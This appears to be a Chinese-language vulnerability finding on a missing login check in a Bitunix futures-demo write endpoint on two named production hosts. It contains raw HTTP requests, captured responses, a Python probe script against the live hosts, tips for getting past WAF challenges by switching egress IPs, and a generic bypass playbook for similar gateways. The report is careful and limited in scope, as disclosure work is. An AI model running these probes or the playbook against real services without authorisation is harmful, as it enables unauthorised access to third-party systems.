# Bitunix futures-demo 私有写 handler 缺失登录门（匿名 code0 + 487B 服务端设置对象）

- 目标：`https://api.bitunix.com`；同一缺陷亦见白标宿主 `https://api.bitunixvip.com`
- 入口：`POST /futures-demo/api/private/v1/user/setting/edit`（`Content-Type: application/json`）
- 归类：unauthorized / 缺失登录鉴权（broken-access-control, missing-authentication）
- 严重度：medium
- 观测时间：2026-11-09 18:16 (+08)
- 同族参照：KB #1050 是 `futures-toc-core` 前缀上的同类缺门（608B / sha16=f2dfbf262a0becc4），**不同服务、不同入口**，不可互相替代

---

## 1. 前置条件

1. `api.bitunix.com:443`（及白标 `api.bitunixvip.com`）可达。
2. 完全匿名：**零 Cookie / 零 Token / 零账号 / 零 Authorization**。
3. 客户端能直连或指定干净出口：
   - curl：`--noproxy '*'`（Windows 用 `curl.exe`），证书问题加 `-k`
   - python requests：`verify=False`、`trust_env=False`
   - 若本机有 TUN / fake-IP / 全局代理，先做 `GET /` 基线，确认真实业务响应而非代理拦截页
4. **只发空体 `{}` 或不存在的字段名**；身份位差分只用自建/授权 uid，绝不携带真实第三方可写值。

---

## 2. 复现步骤与判据

### 2.1 读基线（对照组）

```http
GET /futures-demo/api/private/v1/user/setting HTTP/1.1
Host: api.bitunix.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)
Accept: application/json
```

实测回显：

```
HTTP 200 / 36B / sha16=0e60339639f68064
{"code":10021,"msg":"Not logged-in"}
```

判据：同命名空间的**读**接口对匿名请求正常执行登录检查 ⇒ 基线成立。

### 2.2 核心一发（阳性）

```http
POST /futures-demo/api/private/v1/user/setting/edit HTTP/1.1
Host: api.bitunix.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)
Content-Type: application/json
Content-Length: 2

{}
```

实测回显：

```
HTTP 200 / 487B / sha16=cdb5d8b5137e521f
{"code":0,"msg":"Success","data":{"limitConfirm":true,"marketConfirm":true,
"marketCloseAllConfirm":true,"stopConfirm":true,"orderPageStyle":2,
"positionMode":1,"longShortType":1,...}}
```

`data` 为服务端用户设置/交易偏好对象（材料中可见：limitConfirm、marketConfirm、
marketCloseAllConfirm、stopConfirm、orderPageStyle、positionMode、longShortType、
trailingStop* 等；未观测到的字段不做补充臆测）。

判据：HTTP 200 + `code:0` + `data` 为非空服务端设置对象 + `msg:"Success"`。

### 2.3 稳定性（连发 3 次）

三种 body（空体 `{}`、`{"userId":731396670,"orderPageStyle":1}`、`{"uid":999999999}`）
均返回 `200 / 487B / sha16=cdb5d8b5137e521f`，**逐字节一致**。

### 2.4 入参被忽略（排除 IDOR 叙事）

身份位（userId / uid，含不存在 id）与空体响应逐字节同形 ⇒ handler 忽略输入、
不按身份取数，返回的是服务端侧默认设置对象，**不构成任意用户设置读取**。

### 2.5 跨宿主（模板级扩散）

```http
POST /futures-demo/api/private/v1/user/setting/edit HTTP/1.1
Host: api.bitunixvip.com
Content-Type: application/json

{}
```

```
HTTP 200 / 487B / sha16=cdb5d8b5137e521f
Server: nginx/1.30.1
{"code":0,...,"msg":"Success"}
```

`.com`（Cloudflare 前置）与 `.vip`（nginx/1.30.1）逐字节同形，响应头 Server 不同
⇒ 排除边缘缓存串号，判定为双生产宿主同模板缺陷。

### 2.6 负控（排除统一兜底 / WAF 伪造）

同一出口、同一匿名条件，同服务读接口 `GET /user/setting` 回 `10021`（见 2.1）
⇒ 不是整站匿名放开，也不是 WAF 伪造 200，而是该**写 handler 单点缺登录门**。

---

## 3. 探针（python3，直连/显式代理，忽略系统代理）

```python
import hashlib, json, time, requests

HOSTS = ["api.bitunix.com", "api.bitunixvip.com"]
PATH  = "/futures-demo/api/private/v1/user/setting/edit"
READ  = "/futures-demo/api/private/v1/user/setting"
S = requests.Session()
S.trust_env = False
S.verify = False

def sha16(b):
    return hashlib.sha256(b).hexdigest()[:16]

hdr = {"Content-Type": "application/json",
       "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"}

for host in HOSTS:
    base = f"https://{host}"
    r = S.post(base + PATH, data="{}", headers=hdr, timeout=20)
    print("HIT ", host, r.status_code, len(r.content), sha16(r.content), r.text[:120])
    time.sleep(3.4)
    g = S.get(base + READ, headers=hdr, timeout=20)
    print("BASE", host, g.status_code, len(g.content), sha16(g.content), g.text[:80])
    time.sleep(3.4)

# 身份位差分（用自建/不存在 id，禁止真实第三方 uid）
for body in ({"userId": 731396670, "orderPageStyle": 1}, {"uid": 999999999}):
    r = S.post("https://api.bitunix.com" + PATH, data=json.dumps(body), headers=hdr, timeout=20)
    print("DIFF", body, len(r.content), sha16(r.content))
    time.sleep(3.4)
```

期望：HIT 两宿主均 `200 / 487 / cdb5d8b5137e521f`；BASE 均 `200 / 36 / 0e60339639f68064`
（code10021）；DIFF 与空体同形。

---

## 4. 影响边界（如实主张）

- 已证实：**未授权可达私有写 handler** 并取得**服务端默认用户设置对象**；跨 `.com` / `.vip`
  两个生产宿主逐字节同形。
- 已证否：body 内 `userId` / `uid` 被忽略 ⇒ 非 IDOR，未读取任何他人设置。
- 未测：匿名写入是否真正落库（端点不回显、无可观测持久化），需用带活登录态的
  `GET /user/setting` 或 App 端读回复核；只有读回显示新值才能升级为"匿名篡改交易偏好"。
- **不主张**资金级、不主张账号接管、不主张已篡改他人交易偏好。

---

## 5. 证伪条件（任一出现即本结论不成立）

1. 换任一 egress / UA 后同一空体请求回 `code10021`；
2. body 身份位改动导致响应体长度/sha 分叉（说明按身份取数，改按 IDOR 另立结论）；
3. `GET /user/setting` 匿名也回同一 487B 对象（说明是公共默认模板，另立结论）；
4. `.vip` 宿主响应不同形（降级为单宿主个例）；
5. 响应头出现 `cf-cache-status: HIT` 或 `age>0`（缓存串号，结果作废）。

实测上述 1~4 均未出现；第 5 条以响应头逐发唯一 + 双宿主 Server 不同作为反证。

---

## 6. 与 KB #1050 的区别（避免重复计数）

| 项 | 本条（futures-demo） | KB #1050（futures-toc-core） |
|---|---|---|
| 入口 | `/futures-demo/api/private/v1/user/setting/edit` | `/futures-toc-core/api/private/v1/user/setting/edit` |
| 响应体 | 487B / sha16=cdb5d8b5137e521f | 608B / sha16=f2dfbf262a0becc4 |
| 字段集 | 较少（约 8 类可见偏好） | 25 项 UI 偏好 |
| 宿主 | api.bitunix.com、api.bitunixvip.com | .com、.vip.com、.vip.net |
| 验证 | finding 1612（medium） | finding 1589/1590（high） |

同一类"网关只在 Token 头存在时才校验、缺头直接进业务 handler"的缺陷，但部署在
**两个独立服务**上，需分别验证与分别报。

---

## 7. 失败时的常见原因

1. **全程回 10021**：出口被前置网关按源 IP 风控，或本机 TUN 拿到假响应 —— 换干净出口
   （`--noproxy '*'`）并先做 `GET /` 基线。
2. **回 403 / HTML 挑战页**：Cloudflare / Aliyun WAF 拦截（本环境平台出口 45.32.109.185
   即被 CF 挑战）；换出口。
3. **body 不是 487B**：产品/环境版本不同 —— 重新采集长度、sha16 与字段清单，不要硬套。
4. **疑似缓存**：核对 `cf-cache-status` 与每发唯一 `x-request-id` / `eagleeye-traceid`。
5. **把 608B 的 toc-core 回显套到本条**：两者是不同服务，见第 6 节。

---

## 8. 复用要点（同类自研网关通用打法）

- 鉴权门常是"自定义 Token 头 + 网关过滤器"，逻辑为「头存在 → 校验」：**不带头比带错头
  更容易穿过**。
- 用同命名空间的读/写兄弟路由做对照：读路由回登录错误、写路由回业务成功 ⇒ 写侧漏门。
- 三件防误判：① 同批负控；② 响应头证据（cf-cache-status / 每发唯一 request-id / 实时 Date）；
  ③ 连发 3 次比对 sha16。
- 命中后立刻做身份位差分；不分叉就放弃 IDOR 叙事，别把"泄露默认对象"吹成"任意用户数据读取"。
- 写语义路由只发空体或不存在字段，确认可达即停；持久化必须用独立可信读通道复核。
- App 内层命名空间（`/futures-demo`、`/futures-toc-core`、`/app`、`/web`）要逐个当独立服务打，
  前缀解析不同会命中不同后端。